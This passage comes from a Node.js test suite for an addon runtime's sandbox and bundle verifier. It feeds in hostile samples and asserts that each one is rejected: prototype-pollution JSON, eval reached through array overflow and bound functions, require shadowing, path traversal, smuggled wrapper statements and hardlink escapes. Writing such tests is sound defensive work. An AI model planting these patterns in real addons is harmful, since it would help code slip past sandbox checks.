'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const zlib = require('node:zlib');
const { execFile, execFileSync, spawnSync } = require('node:child_process');

const acorn = require('acorn');
const { analyzeModuleGraph } = require('../../packages/sdk/src/js-sink-analyzer');
const { verifyRemoteBundleAst, buildRemoteRuntimeBundleSource, buildAddonUserscript } = require('../../scripts/build-remote');
const {
  REMOTE_WRAPPER_PARAMS,
  preprocessModuleSource,
  emitRegisterModulesFunctionSource,
} = require('../../src/runtime/shared/plugin-module-emitter');
const { createRendererKernel } = require('../../src/runtime/renderer/kernel');
const { createStorageV3 } = require('../../src/runtime/renderer/storage-v3');
const { createSchemaUiController } = require('../../src/runtime/renderer/ui-schema-renderer');
const { createToastAndDialogManager } = require('../../src/runtime/renderer/toast-manager');
const {
  snapshotRendererBundleInMemory,
  snapshotRendererBundleInMemoryAsync,
  computeBundleStatVector,
} = require('../../src/runtime/shared/renderer-bundle-snapshot');
const {
  readVerifiedRendererBundleAsync,
  loadVerifiedMainHookModule,
} = require('../../src/runtime/main/trust-verifier');
const { createHostAdminService } = require('../../src/runtime/main/host-admin-service');
const { evaluateTrustDecision } = require('../../src/core/trust-policy-port');
const { isStrictDiagnosticCode } = require('../../src/core/diagnostic-normalizer');
const { packRuntimeRelease } = require('../../scripts/pack-runtime-release');
const { validateAddonManifest, validateRendererBundleStaticSpec } = require('../../src/core/manifest-validator');
const { normalizeManifest } = require('../../src/core/manifest-normalizer');
const { createNodeFileSystemPort } = require('../../src/adapters/node-fs-port');
const { registerAddon } = require('../../src/adapters/remote-web/remote-bootstrap');
const { transpileSingleEsmModule, transpileEsmTreeToCjsDir } = require('../../packages/sdk/src/esm-cjs-transpiler');
const agAddonCli = require('../../packages/sdk/bin/ag-addon');
const { createTestHost } = require('../../packages/sdk/src/test-host');

const REMOTE_PARAM_STR = REMOTE_WRAPPER_PARAMS.join(', ');

function makeTempDir(prefix) {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

function runIsolatedNodeCjs(scriptSource, payload = {}) {
  return new Promise((resolve, reject) => {
    const tmpDir = makeTempDir('extenra-t-');
    const scriptPath = path.join(tmpDir, 'run.cjs');
    const payloadPath = path.join(tmpDir, 'payload.json');
    fs.writeFileSync(payloadPath, JSON.stringify(payload), 'utf8');
    fs.writeFileSync(scriptPath, scriptSource, 'utf8');
    execFile(
      process.execPath,
      [scriptPath, payloadPath],
      { encoding: 'utf8', shell: false, timeout: 30000, maxBuffer: 8 * 1024 * 1024 },
      (err, stdout, stderr) => {
        try {
          fs.rmSync(tmpDir, { recursive: true, force: true });
        } catch (rmErr) { if (rmErr && !['ENOENT', 'EBUSY', 'EPERM'].includes(rmErr.code)) throw rmErr; }
        if (err) {
          err.stdout = stdout;
          err.stderr = stderr;
          reject(err);
          return;
        }
        const lines = String(stdout || '').trim().split(/\r?\n/).filter(Boolean);
        try {
          resolve(JSON.parse(lines[lines.length - 1] || '{}'));
        } catch (parseErr) {
          reject(new Error(`Failed to parse isolated output: ${parseErr.message}\nSTDOUT:\n${stdout}\nSTDERR:\n${stderr}`));
        }
      }
    );
  });
}

async function waitForCondition(predicate, timeoutMs = 2000) {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    const val = predicate();
    if (val) return val;
    await new Promise((resolve) => setTimeout(resolve, 2));
  }
  return predicate();
}

function resolveNpmCliScript() {
  const candidates = [];
  if (typeof process.env.npm_execpath === 'string' && /\.(?:c|m)?js$/i.test(process.env.npm_execpath)) {
    candidates.push(process.env.npm_execpath);
  }
  const nodeDir = path.dirname(process.execPath);
  candidates.push(
    path.join(nodeDir, 'node_modules', 'npm', 'bin', 'npm-cli.js'),
    path.join(nodeDir, '..', 'lib', 'node_modules', 'npm', 'bin', 'npm-cli.js')
  );
  for (const candidate of candidates) {
    if (candidate && fs.existsSync(candidate)) return candidate;
  }
  return null;
}

function extractTarGzToDir(tgzPath, destDir) {
  const tarBuf = zlib.gunzipSync(fs.readFileSync(tgzPath));
  const entries = [];
  let offset = 0;
  let pendingLongName = null;
  while (offset + 512 <= tarBuf.length) {
    const header = tarBuf.subarray(offset, offset + 512);
    offset += 512;
    let allZero = true;
    for (let i = 0; i < 512; i += 1) {
      if (header[i] !== 0) {
        allZero = false;
        break;
      }
    }
    if (allZero) break;
    const rawName = header.subarray(0, 100).toString('utf8').replace(/\0.*$/, '');
    const rawPrefix = header.subarray(345, 500).toString('utf8').replace(/\0.*$/, '');
    const sizeStr = header.subarray(124, 136).toString('utf8').replace(/\0.*$/, '').trim();
    const size = sizeStr ? Number.parseInt(sizeStr, 8) : 0;
    const typeFlag = String.fromCharCode(header[156] || 48);
    const body = tarBuf.subarray(offset, offset + size);
    offset += Math.ceil(size / 512) * 512;

    if (typeFlag === 'L') {
      pendingLongName = body.toString('utf8').replace(/\0.*$/, '');
      continue;
    }
    if (typeFlag === 'x' || typeFlag === 'g') {
      const paxText = body.toString('utf8');
      const m = /\bpath=([^\n]+)/.exec(paxText);
      if (m && typeFlag === 'x') pendingLongName = m[1];
      continue;
    }
    const relPath = pendingLongName || (rawPrefix ? `${rawPrefix}/${rawName}` : rawName);
    pendingLongName = null;
    const normalized = relPath.replace(/\\/g, '/').replace(/^\/+/, '');
    if (!normalized || normalized.includes('..')) continue;
    entries.push(normalized);
    const outPath = path.join(destDir, ...normalized.split('/'));
    if (typeFlag === '5' || normalized.endsWith('/')) {
      fs.mkdirSync(outPath, { recursive: true });
    } else if (typeFlag === '0' || typeFlag === '\0') {
      fs.mkdirSync(path.dirname(outPath), { recursive: true });
      fs.writeFileSync(outPath, body);
    }
  }
  return entries;
}

async function runWithZeroSyncSpy(label, fn) {
  const syncKeys = Object.keys(fs).filter((k) => k.endsWith('Sync') && typeof fs[k] === 'function');
  const orig = Object.create(null);
  const hits = [];
  for (const k of syncKeys) {
    orig[k] = fs[k];
    fs[k] = function (...args) {
      hits.push(k);
      return orig[k].apply(this, args);
    };
  }
  try {
    const res = await fn();
    assert.deepEqual(hits, [], `${label} must execute 0 fs.*Sync calls`);
    return res;
  } finally {
    for (const k of syncKeys) fs[k] = orig[k];
  }
}

function createV4Manifest(overrides = {}) {
  return {
    schemaVersion: 4,
    apiVersion: 3,
    pluginId: 'com.example.boundary',
    displayName: 'Boundary Addon',
    version: '1.0.0',
    trustLevel: 'restricted',
    capabilities: ['renderer'],
    entry: {
      rendererBundle: {
        rootDir: 'src',
        entryFile: 'index.js',
        format: 'cjs',
      },
    },
    isolation: {
      noTranslate: true,
      i18nSelfManaged: false,
    },
    ...overrides,
  };
}

function createMinimalMockDocForKernel() {
  return {
    documentElement: {
      setAttribute() {},
      removeAttribute() {},
      getAttribute() { return null; },
    },
    body: {
      appendChild() {},
      removeChild() {},
    },
    querySelector() { return null; },
    querySelectorAll() { return []; },
    createElement() {
      return {
        style: {},
        setAttribute() {},
        removeAttribute() {},
        getAttribute() { return null; },
        appendChild() {},
        removeChild() {},
        remove() {},
        addEventListener() {},
        removeEventListener() {},
      };
    },
  };
}

function createKernelForTest() {
  const errors = [];
  const kernel = createRendererKernel(createMinimalMockDocForKernel(), undefined);
  const token = 'v600-test-kernel-token-0123456789';
  const bootRes = kernel.boot({
    surface: 'desktop',
    hostToken: token,
    hostBridge: {
      setPortalClaim: () => {},
      saveSettings: async () => ({ ok: true }),
      reportError: (pluginId, detail) => errors.push({ pluginId, detail }),
      ping: async () => ({ ok: true }),
    },
  });
  assert.equal(bootRes && bootRes.ok, true, `createKernelForTest boot failed: ${JSON.stringify(bootRes)}`);
  return { kernel, token, errors };
}

test('TC-V600-08: analyzeModuleGraph enforces preprocessing, JSON depth/overflow, require shadowing, and bound-call/fn overflow boundaries', () => {
  // 1. Non-string module source, forbidden raw sequence, BOM + shebang handling, syntax errors, and missing entry
  const nonStrRes = analyzeModuleGraph(new Map([['index.js', 12345]]), 'index.js');
  assert.equal(nonStrRes.ok, false);
  assert.ok(nonStrRes.violations.some((v) => v.includes('ERR_BUNDLE_SYNTAX_INVALID')));

  const rawSeqRes = analyzeModuleGraph(
    new Map([['index.js', 'module.exports = function() { const x = "</script>"; return x; };']]),
    'index.js'
  );
  assert.equal(rawSeqRes.ok, false);
  assert.ok(rawSeqRes.violations.some((v) => v.includes('forbidden-raw-sequence')));

  const bomShebangRes = analyzeModuleGraph(
    new Map([['index.js', '\uFEFF#!/usr/bin/env node\nmodule.exports = function(ctx) { ctx.log("ok"); };']]),
    'index.js'
  );
  assert.equal(bomShebangRes.ok, true, `Expected BOM+shebang valid: ${JSON.stringify(bomShebangRes.violations)}`);

  const syntaxErrRes = analyzeModuleGraph(new Map([['index.js', 'module.exports = function( {']]), 'index.js');
  assert.equal(syntaxErrRes.ok, false);
  assert.ok(syntaxErrRes.violations.some((v) => v.includes('ERR_BUNDLE_SYNTAX_INVALID')));

  const missingEntryRes = analyzeModuleGraph(new Map([['index.js', 'module.exports = () => {};']]), 'missing.js');
  assert.equal(missingEntryRes.ok, false);
  assert.ok(missingEntryRes.violations.some((v) => v.includes('ERR_BUNDLE_MODULE_NOT_FOUND')));

  // 2. JSON module depth limit (>64), forbidden __proto__ key, and >48-item array overflow sink detection
  let deepJson = '"leaf"';
  for (let i = 0; i < 66; i += 1) deepJson = `{"n":${deepJson}}`;
  const deepJsonRes = analyzeModuleGraph(
    new Map([
      ['data.json', deepJson],
      ['index.js', 'const d = require("./data.json"); module.exports = () => d;'],
    ]),
    'index.js'
  );
  assert.equal(deepJsonRes.ok, false);
  assert.ok(deepJsonRes.violations.some((v) => v.includes('ERR_JSON_MAX_DEPTH_EXCEEDED')));

  const protoJsonRes = analyzeModuleGraph(
    new Map([
      ['bad.json', '{"__proto__":{"polluted":true}}'],
      ['index.js', 'const b = require("./bad.json"); module.exports = () => b;'],
    ]),
    'index.js'
  );
  assert.equal(protoJsonRes.ok, false);
  assert.ok(protoJsonRes.violations.some((v) => v.includes('ERR_UNSAFE_JSON_PROTO_KEY')));

  const overflowArr = JSON.stringify(Array.from({ length: 55 }, (_, i) => (i === 52 ? 'eval' : `k${i}`)));
  const arrOverflowSinkRes = analyzeModuleGraph(
    new Map([
      ['keys.json', overflowArr],
      ['index.js', 'const ks = require("./keys.json"); module.exports = () => globalThis[ks[52]]("1+1");'],
    ]),
    'index.js'
  );
  assert.equal(arrOverflowSinkRes.ok, false);

  // 3. Require audit: function/catch shadowing, parent directory traversal escape, and nested relative ../ resolution
  const fnShadowRes = analyzeModuleGraph(
    new Map([['index.js', 'function require() { return {}; } module.exports = () => require("./x");']]),
    'index.js'
  );
  assert.equal(fnShadowRes.ok, false);
  assert.ok(fnShadowRes.violations.some((v) => v.includes('require redeclaration')));

  const catchShadowRes = analyzeModuleGraph(
    new Map([['index.js', 'try { throw new Error("x"); } catch (require) { void require; } module.exports = () => {};']]),
    'index.js'
  );
  assert.equal(catchShadowRes.ok, false);
  assert.ok(catchShadowRes.violations.some((v) => v.includes('require catch shadowing')));

  const escapeSpecRes = analyzeModuleGraph(
    new Map([
      ['sub/a.js', 'const x = require("../../outside.js"); module.exports = x;'],
      ['index.js', 'module.exports = require("./sub/a");'],
    ]),
    'index.js'
  );
  assert.equal(escapeSpecRes.ok, false);
  assert.ok(escapeSpecRes.violations.some((v) => v.includes('unresolved module')));

  const validNestedParentRes = analyzeModuleGraph(
    new Map([
      ['shared/util.js', 'exports.msg = "safe";'],
      ['features/panel.js', 'const u = require("../shared/util"); exports.run = (ctx) => ctx.log(u.msg);'],
      ['index.js', 'const p = require("./features/panel"); module.exports = (ctx) => p.run(ctx);'],
    ]),
    'index.js'
  );
  assert.equal(validNestedParentRes.ok, true, `Unexpected violations: ${JSON.stringify(validNestedParentRes.violations)}`);

  // 4. Bound-call and bound-function saturation / merge boundaries fail closed when combined with dynamic sinks
  const manyBoundFns = [
    'const g = globalThis;',
    'function f0(k) { return g[k]; }',
    'function f1(k) { return g[k]; }',
    'function f2(k) { return g[k]; }',
    'function f3(k) { return g[k]; }',
    'function f4(k) { return g[k]; }',
    'function f5(k) { return g[k]; }',
    'function f6(k) { return g[k]; }',
    'function f7(k) { return g[k]; }',
    'function f8(k) { return g[k]; }',
    'let h = f0.bind(null, "a");',
    'if (Math.random() > 0.1) h = f1.bind(null, "b");',
    'if (Math.random() > 0.2) h = f2.bind(null, "c");',
    'if (Math.random() > 0.3) h = f3.bind(null, "d");',
    'if (Math.random() > 0.4) h = f4.bind(null, "e");',
    'if (Math.random() > 0.5) h = f5.bind(null, "f");',
    'if (Math.random() > 0.6) h = f6.bind(null, "g");',
    'if (Math.random() > 0.7) h = f7.bind(null, "h");',
    'if (Math.random() > 0.8) h = f8.bind(null, "eval");',
    'h()("1+1");',
  ].join('\n');
  const boundFnOverflowRes = agAddonCli.scanUnsafeSinksAst(manyBoundFns);
  assert.equal(boundFnOverflowRes.ok, false);

  const sameTagBoundCalls = [
    'const s = "safe";',
    'let fn = s.slice.bind(s, 0);',
    'if (Math.random() > 0.2) fn = s.slice.bind(s, 0);',
    'if (Math.random() > 0.4) fn = s.slice.bind(s, 1);',
    'if (Math.random() > 0.6) fn = s.slice.bind(s, 2);',
    'const out = fn();',
    'void out;',
  ].join('\n');
  const sameTagRes = agAddonCli.scanUnsafeSinksAst(sameTagBoundCalls);
  assert.equal(sameTagRes.ok, true);
});

test('TC-V600-09: verifyRemoteBundleAst rejects malformed registerModules, non-static descriptors, invalid wrappers, and outer lexical captures', () => {
  const wrapDescriptor = (descriptorExpr, extraBody = '') => `
    (function(d) {
      'use strict';
      const rt = typeof globalThis !== 'undefined' ? globalThis.__addonHostRemoteRuntime : null;
      if (!rt || typeof rt.registerAddon !== 'function') { return; }
      rt.registerAddon(d);
      ${extraBody}
    })(${descriptorExpr});
  `;

  const validReg = `function(defineJs, defineJson) {
    'use strict';
    defineJs("index.js", function(${REMOTE_PARAM_STR}) {
      'use strict';
      module.exports = function(ctx) { ctx.log("ok"); };
    });
    defineJson("cfg.json", '{"n":-1,"arr":[1,true,null],"obj":{"a":"b"}}');
  }`;

  // 1. Valid modular userscript with negative literal metadata and JSON module passes
  const validSrc = wrapDescriptor(`{
    pluginMeta: { pluginId: "com.example.mod", displayName: "Mod", version: "1.0.0", loadOrder: -1 },
    entryKey: "index.js",
    registerModules: ${validReg}
  }`);
  const validRes = verifyRemoteBundleAst(validSrc);
  assert.equal(validRes.ok, true, `Expected valid userscript: ${JSON.stringify(validRes.violations)}`);

  // 2. Zero-arg IIFE with const d = {...}; rt.registerAddon(d); passes
  const zeroArgIife = `
    (function() {
      'use strict';
      const d = {
        pluginMeta: { pluginId: "com.example.zeroarg", displayName: "ZeroArg", version: "1.0.0" },
        entryKey: "index.js",
        registerModules: ${validReg}
      };
      const rt = globalThis.__addonHostRemoteRuntime;
      if (!rt || typeof rt.registerAddon !== 'function') { return; }
      rt.registerAddon(d);
    })();
  `;
  const zeroArgRes = verifyRemoteBundleAst(zeroArgIife);
  assert.equal(zeroArgRes.ok, true, `Expected zero-arg IIFE valid: ${JSON.stringify(zeroArgRes.violations)}`);

  // 3. Invalid registerModules shapes: async, duplicate params, non-call statement, spread arg, duplicate module key, bad json, unknown callee
  const badRegs = [
    ['async function(a, b) {}', 'FORBIDDEN_REGISTER_MODULES_STATEMENT:invalid-fn'],
    ['function(a, a) {}', 'FORBIDDEN_REGISTER_MODULES_STATEMENT:invalid-params'],
    ['function(a, b) { const sneak = 1; void sneak; }', 'FORBIDDEN_REGISTER_MODULES_STATEMENT:non-call-stmt'],
    ['function(a, b) { a("index.js", ...[]); }', 'FORBIDDEN_REGISTER_MODULES_STATEMENT:invalid-call-shape'],
    [
      `function(a, b) {
        a("index.js", function(${REMOTE_PARAM_STR}) {});
        a("index.js", function(${REMOTE_PARAM_STR}) {});
      }`,
      'ERR_BUNDLE_DUPLICATE_MODULE:index.js',
    ],
    ['function(a, b) { a("index.js", function(module) {}); }', 'FORBIDDEN_REGISTER_MODULES_STATEMENT:invalid-module-wrapper'],
    ['function(a, b) { b("cfg.json", 123); }', 'FORBIDDEN_REGISTER_MODULES_STATEMENT:invalid-json-literal'],
    ['function(a, b) { b("cfg.json", "{broken"); }', 'FORBIDDEN_REGISTER_MODULES_STATEMENT:invalid-json'],
    ['function(a, b) { other("index.js", "x"); }', 'FORBIDDEN_REGISTER_MODULES_STATEMENT:unknown-callee'],
  ];
  for (const [regCode, expectedFrag] of badRegs) {
    const src = wrapDescriptor(`{
      pluginMeta: { pluginId: "com.example.badreg", displayName: "BadReg", version: "1.0.0" },
      entryKey: "index.js",
      registerModules: ${regCode}
    }`);
    const res = verifyRemoteBundleAst(src);
    assert.equal(res.ok, false, `Expected failure for ${expectedFrag}`);
    assert.ok(
      res.violations.some((v) => v.includes(expectedFrag)),
      `Expected violation containing "${expectedFrag}", got ${JSON.stringify(res.violations)}`
    );
  }

  // 4. Descriptor metadata violations: computed property, unknown key, non-string entryKey, regex literal, missing registerModules
  const badDescCases = [
    ['{ ["pluginMeta"]: {}, entryKey: "index.js", registerModules: ' + validReg + ' }', 'FORBIDDEN_DESCRIPTOR_KEY'],
    ['{ pluginMeta: {}, evilKey: 1, entryKey: "index.js", registerModules: ' + validReg + ' }', 'FORBIDDEN_DESCRIPTOR_KEY'],
    ['{ pluginMeta: {}, entryKey: 123, registerModules: ' + validReg + ' }', 'FORBIDDEN_NON_STATIC_DESCRIPTOR_METADATA:entryKey'],
    ['{ pluginMeta: /re/, entryKey: "index.js", registerModules: ' + validReg + ' }', 'FORBIDDEN_NON_STATIC_DESCRIPTOR_METADATA:pluginMeta'],
    ['{ pluginMeta: {}, entryKey: "index.js" }', 'FORBIDDEN_REGISTER_MODULES_STATEMENT:missing-entry-or-registerModules'],
  ];
  for (const [descExpr, expectedFrag] of badDescCases) {
    const res = verifyRemoteBundleAst(wrapDescriptor(descExpr));
    assert.equal(res.ok, false);
    assert.ok(
      res.violations.some((v) => v.includes(expectedFrag)),
      `Expected "${expectedFrag}", got ${JSON.stringify(res.violations)}`
    );
  }

  // 5. Wrapper with smuggled extra statement fails closed
  const extraStmtRes = verifyRemoteBundleAst(
    wrapDescriptor(
      `{ pluginMeta: { pluginId: "com.example.extra" }, entryKey: "index.js", registerModules: ${validReg} }`,
      'globalThis.__smuggled = 1;'
    )
  );
  assert.equal(extraStmtRes.ok, false);
  assert.ok(extraStmtRes.violations.some((v) => v.includes('FORBIDDEN_BUNDLE_WRAPPER_STATEMENT')));

  // 6. Outer lexical capture inside module wrapper is rejected, while locally shadowed destructuring/catch/fn is allowed
  const outerCaptureSrc = `
    (function(d) {
      'use strict';
      const rt = globalThis.__addonHostRemoteRuntime;
      if (!rt || typeof rt.registerAddon !== 'function') { return; }
      rt.registerAddon(d);
    })({
      pluginMeta: { pluginId: "com.example.capture" },
      entryKey: "index.js",
      registerModules: function(defineJs, defineJson) {
        'use strict';
        defineJs("index.js", function(${REMOTE_PARAM_STR}) {
          'use strict';
          module.exports = function() { return rt; };
        });
      }
    });
  `;
  const captureRes = verifyRemoteBundleAst(outerCaptureSrc);
  assert.equal(captureRes.ok, false);
  assert.ok(captureRes.violations.some((v) => v.includes('FORBIDDEN_OUTER_LEXICAL_CAPTURE:rt')));

  const localShadowSrc = `
    (function(d) {
      'use strict';
      const rt = globalThis.__addonHostRemoteRuntime;
      if (!rt || typeof rt.registerAddon !== 'function') { return; }
      rt.registerAddon(d);
    })({
      pluginMeta: { pluginId: "com.example.shadow" },
      entryKey: "index.js",
      registerModules: function(defineJs, defineJson) {
        'use strict';
        defineJs("index.js", function(${REMOTE_PARAM_STR}) {
          'use strict';
          function helper({ a: rt = 1 }, [d, ...rest]) {
            class LocalC {}
            try { return [rt, d, rest, LocalC]; } catch (e) { return e; }
          }
          module.exports = function() { return helper({ a: 2 }, [3, 4]); };
        });
      }
    });
  `;
  const shadowRes = verifyRemoteBundleAst(localShadowSrc);
  assert.equal(shadowRes.ok, true, `Expected local shadow allowed: ${JSON.stringify(shadowRes.violations)}`);
});

test('TC-V600-10: kernel.runStagedModuleBundle enforces key validation, entry activation forms, JSON depth, module limits, and error rollback', async () => {
  const { kernel, token, errors } = createKernelForTest();
  const stagePlugin = (pluginId) => {
    const staged = kernel.stagePluginHandle(
      { pluginId, displayName: pluginId, trustLevel: 'restricted', capabilities: ['renderer'] },
      token,
      null
    );
    assert.equal(staged.ok, true);
    return staged.runNonce;
  };

  // 1. Non-function registerModulesFn and invalid entry keys
  const badFnRes = await kernel.runStagedModuleBundle(stagePlugin('com.ex.badfn'), null, 'index.js');
  assert.equal(badFnRes.ok, false);
  assert.match(badFnRes.error, /ERR_PLUGIN_RUNNER_REQUIRED/);

  for (const badKey of ['', 'a'.repeat(513), '/abs.js', 'C:drive.js', 'bad\x01.js', 'a\\b.js', '../escape.js', 'index.json']) {
    const res = await kernel.runStagedModuleBundle(stagePlugin(`com.ex.key.${badKey.length}`), () => {}, badKey);
    assert.equal(res.ok, false);
    assert.match(res.error, /ERR_BUNDLE_MODULE_NOT_FOUND/);
  }

  // 2. Registry mutation guards: invalid key, duplicate key, >256 modules, wrong defineJs/defineJson types, missing entry
  const invalidRegKey = await kernel.runStagedModuleBundle(
    stagePlugin('com.ex.invkey'),
    (defineJs) => defineJs('../bad.js', () => {}),
    'index.js'
  );
  assert.equal(invalidRegKey.ok, false);
  assert.match(invalidRegKey.error, /ERR_BUNDLE_SYNTAX_INVALID/);

  const dupReg = await kernel.runStagedModuleBundle(
    stagePlugin('com.ex.dup'),
    (defineJs) => {
      defineJs('index.js', () => {});
      defineJs('index.js', () => {});
    },
    'index.js'
  );
  assert.equal(dupReg.ok, false);
  assert.match(dupReg.error, /ERR_BUNDLE_DUPLICATE_MODULE/);

  const overLimit = await kernel.runStagedModuleBundle(
    stagePlugin('com.ex.limit'),
    (defineJs) => {
      for (let i = 0; i < 257; i += 1) {
        defineJs(`m${i}.js`, () => {});
      }
    },
    'm0.js'
  );
  assert.equal(overLimit.ok, false);
  assert.match(overLimit.error, /ERR_BUNDLE_FILE_LIMIT_EXCEEDED/);

  const badJsExt = await kernel.runStagedModuleBundle(
    stagePlugin('com.ex.badjsext'),
    (defineJs) => defineJs('data.json', () => {}),
    'index.js'
  );
  assert.equal(badJsExt.ok, false);
  assert.match(badJsExt.error, /ERR_BUNDLE_SYNTAX_INVALID/);

  const badJsonExt = await kernel.runStagedModuleBundle(
    stagePlugin('com.ex.badjsonext'),
    (_defineJs, defineJson) => defineJson('index.js', '{}'),
    'index.js'
  );
  assert.equal(badJsonExt.ok, false);
  assert.match(badJsonExt.error, /ERR_BUNDLE_SYNTAX_INVALID/);

  const missingEntry = await kernel.runStagedModuleBundle(
    stagePlugin('com.ex.missingentry'),
    (defineJs) => defineJs('other.js', () => {}),
    'index.js'
  );
  assert.equal(missingEntry.ok, false);
  assert.match(missingEntry.error, /ERR_BUNDLE_MODULE_NOT_FOUND/);

  // 3. Relative require boundaries: non-relative, control char, escape root, empty stack, missing target, valid ../sibling
  const reqErrors = [
    ['sub/index.js', 'fs'],
    ['sub/index.js', './bad\x01'],
    ['sub/index.js', '../../escape'],
    ['index.js', './'],
    ['sub/index.js', './nope'],
  ];
  for (let i = 0; i < reqErrors.length; i += 1) {
    const [modPath, spec] = reqErrors[i];
    const res = await kernel.runStagedModuleBundle(
      stagePlugin(`com.ex.reqerr${i}`),
      (defineJs) => {
        defineJs(modPath, (_m, _e, req) => {
          req(spec);
        });
      },
      modPath
    );
    assert.equal(res.ok, false);
    assert.match(res.error, /ERR_BUNDLE_MODULE_NOT_FOUND/);
  }

  let parentResolvedVal = null;
  const parentOk = await kernel.runStagedModuleBundle(
    stagePlugin('com.ex.parentok'),
    (defineJs) => {
      defineJs('shared/val.js', (m) => {
        m.exports = { answer: 42 };
      });
      defineJs('sub/deep/index.js', (m, _e, req) => {
        const v = req('../../shared/val');
        m.exports = () => {
          parentResolvedVal = v.answer;
        };
      });
    },
    'sub/deep/index.js'
  );
  assert.equal(parentOk.ok, true);
  assert.equal(parentResolvedVal, 42);

  // 4. Deeply nested JSON (>64) fails closed with ERR_JSON_MAX_DEPTH_EXCEEDED
  let deepJson = '1';
  for (let i = 0; i < 66; i += 1) deepJson = `{"a":${deepJson}}`;
  const deepJsonRes = await kernel.runStagedModuleBundle(
    stagePlugin('com.ex.deepjson'),
    (defineJs, defineJson) => {
      defineJson('deep.json', deepJson);
      defineJs('index.js', (m, _e, req) => {
        req('./deep.json');
        m.exports = () => {};
      });
    },
    'index.js'
  );
  assert.equal(deepJsonRes.ok, false);
  assert.match(deepJsonRes.error, /ERR_JSON_MAX_DEPTH_EXCEEDED/);

  // 5. All activation export forms: {setup}, {activate}, {default:fn}, {default:{setup}}, {default:{activate}}, invalid non-callable, async reject
  const called = [];
  const forms = [
    ['setup', (m) => { m.exports = { tag: 'setup', setup() { called.push(this.tag); } }; }],
    ['activate', (m) => { m.exports = { tag: 'activate', activate() { called.push(this.tag); } }; }],
    ['defFn', (m) => { m.exports = { default() { called.push('defFn'); } }; }],
    ['defSetup', (m) => { m.exports = { default: { tag: 'defSetup', setup() { called.push(this.tag); } } }; }],
    ['defAct', (m) => { m.exports = { default: { tag: 'defAct', activate() { called.push(this.tag); } } }; }],
  ];
  for (const [label, factory] of forms) {
    const res = await kernel.runStagedModuleBundle(
      stagePlugin(`com.ex.form.${label}`),
      (defineJs) => defineJs('index.js', factory),
      'index.js'
    );
    assert.equal(res.ok, true);
  }
  assert.deepEqual(called, ['setup', 'activate', 'defFn', 'defSetup', 'defAct']);

  for (const badExport of [42, { foo: 1 }, { default: { nope: true } }]) {
    const res = await kernel.runStagedModuleBundle(
      stagePlugin(`com.ex.badexp.${typeof badExport}`),
      (defineJs) => defineJs('index.js', (m) => { m.exports = badExport; }),
      'index.js'
    );
    assert.equal(res.ok, false);
    assert.match(res.error, /ERR_PLUGIN_RUNNER_REQUIRED/);
  }

  const asyncFail = await kernel.runStagedModuleBundle(
    stagePlugin('com.ex.asyncfail'),
    (defineJs) => {
      defineJs('index.js', (m) => {
        m.exports = async () => {
          throw new Error('async-boom');
        };
      });
    },
    'index.js'
  );
  assert.equal(asyncFail.ok, false);
  assert.match(asyncFail.error, /async-boom/);
  const recorded = kernel.getErrors(token);
  assert.ok(recorded.some((e) => e.pluginId === 'com.ex.asyncfail' && String(e.error || e.message || e.detail || '').includes('async-boom')));
});

test('TC-V600-11: renderer-bundle-snapshot and computeBundleStatVector enforce size/count/path/overlap limits and cache invalidation', () => {
  const tmpDir = makeTempDir('extenra-v6-snap-');
  try {
    const pluginDir = path.join(tmpDir, 'plugin');
    const srcDir = path.join(pluginDir, 'src');
    fs.mkdirSync(path.join(srcDir, 'sub'), { recursive: true });
    fs.writeFileSync(path.join(srcDir, 'index.js'), 'module.exports = () => {};\n', 'utf8');
    fs.writeFileSync(path.join(srcDir, 'sub', 'helper.cjs'), 'exports.v = 1;\n', 'utf8');
    fs.writeFileSync(path.join(srcDir, 'README.md'), '# ignored\n', 'utf8');
    fs.writeFileSync(path.join(srcDir, 'helper.test.js'), '/* ignored */\n', 'utf8');

    const spec = { rootDir: 'src', entryFile: 'index.js', format: 'cjs' };
    const snap = snapshotRendererBundleInMemory(pluginDir, spec);
    assert.equal(snap.fileCount, 2);
    assert.equal(snap.files.has('README.md'), false);
    assert.equal(snap.files.has('helper.test.js'), false);

    // computeBundleStatVector produces deterministic stat vector and invalidates when file content changes
    const sv1 = computeBundleStatVector(pluginDir, spec);
    assert.ok(sv1 && typeof sv1.cacheKey === 'string' && typeof sv1.statVector === 'string');
    fs.writeFileSync(path.join(srcDir, 'sub', 'helper.cjs'), 'exports.v = 222;\n', 'utf8');
    const sv2 = computeBundleStatVector(pluginDir, spec);
    assert.ok(sv2 && sv2.statVector !== sv1.statVector);

    // Hardlink inside bundle causes computeBundleStatVector to fail closed (null) and snapshot to throw
    const hlTarget = path.join(tmpDir, 'hl-helper.cjs');
    fs.linkSync(path.join(srcDir, 'sub', 'helper.cjs'), hlTarget);
    assert.equal(computeBundleStatVector(pluginDir, spec), null);
    assert.throws(() => snapshotRendererBundleInMemory(pluginDir, spec), /ERR_BUNDLE_SYMLINK_ESCAPE/);
    fs.unlinkSync(hlTarget);

    // Missing root / missing pluginDir / data overlap / mainHook overlap / missing entry
    assert.throws(() => snapshotRendererBundleInMemory(path.join(tmpDir, 'nope'), spec), /ERR_BUNDLE_ROOT_NOT_FOUND/);
    assert.equal(computeBundleStatVector(path.join(tmpDir, 'nope'), spec), null);

    fs.mkdirSync(path.join(pluginDir, 'data'), { recursive: true });
    fs.writeFileSync(path.join(pluginDir, 'data', 'index.js'), 'module.exports = () => {};', 'utf8');
    assert.throws(
      () => snapshotRendererBundleInMemory(pluginDir, { rootDir: 'data', entryFile: 'index.js', format: 'cjs' }),
      /ERR_RENDERER_BUNDLE_OVERLAP_FORBIDDEN/
    );

    assert.throws(
      () => snapshotRendererBundleInMemory(pluginDir, spec, { mainHookScript: 'src/index.js' }),
      /ERR_RENDERER_BUNDLE_OVERLAP_FORBIDDEN/
    );
    assert.throws(
      () => snapshotRendererBundleInMemory(pluginDir, { rootDir: 'src', entryFile: 'missing.js', format: 'cjs' }),
      /ERR_BUNDLE_MODULE_NOT_FOUND/
    );

    // Single file exceeding 512 KiB fails closed
    const bigDir = path.join(tmpDir, 'big-plugin');
    fs.mkdirSync(path.join(bigDir, 'src'), { recursive: true });
    fs.writeFileSync(path.join(bigDir, 'src', 'index.js'), 'a'.repeat(512 * 1024 + 8), 'utf8');
    assert.throws(() => snapshotRendererBundleInMemory(bigDir, spec), /ERR_BUNDLE_SIZE_LIMIT_EXCEEDED/);

    // Exceeding 256 files fails closed in both snapshot and statVector
